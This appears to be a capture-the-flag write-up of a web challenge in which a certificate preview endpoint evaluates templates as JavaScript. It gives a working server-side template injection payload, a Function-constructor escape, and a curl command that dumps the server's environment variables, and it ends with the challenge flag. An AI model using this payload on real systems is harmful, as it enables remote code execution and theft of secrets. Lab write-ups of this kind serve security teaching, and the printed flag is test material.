# EduLab - Certificado a la Medida

**Category:** Web  
**Points:** 100  
**Difficulty:** medium  
**Date solved:** 2026-12-07  
**Connection:** http://chals.tropicalhunters.com:9015  

## Challenge statement

EduLab's certificate generator lets students preview a certificate from an editable template with placeholders. The preview endpoint evaluates that template as code.

## Status

Solved. Full technical write-up below.

## Summary

EduLab's certificate generator offers an editable template with placeholders such as
`{{ nombre }}`, `{{ curso }}`, and `{{ fecha }}`, plus a preview button that posts the
raw template body to `POST /api/certificates/preview`.

## Vulnerability

The template body is evaluated as a JavaScript expression without any sandboxing.
`{{ 7*7 }}` returns `49`, and `{{ "".constructor.constructor("return process.version")() }}`
confirms the classic Function-constructor escape into arbitrary JavaScript.

## Exploitation

```bash
curl -s -b cookies.txt -X POST http://chals.tropicalhunters.com:9015/api/certificates/preview \
  -H "Content-Type: application/json" \
  -d '{"template":"{{ \"\".constructor.constructor(\"return JSON.stringify(process.env)\")() }}"}'
```

The response dumps the full `process.env`, including `SECRET_FLAG`.

## Flag

```
TH{ssti_plantilla_de_certificado_rce}
```
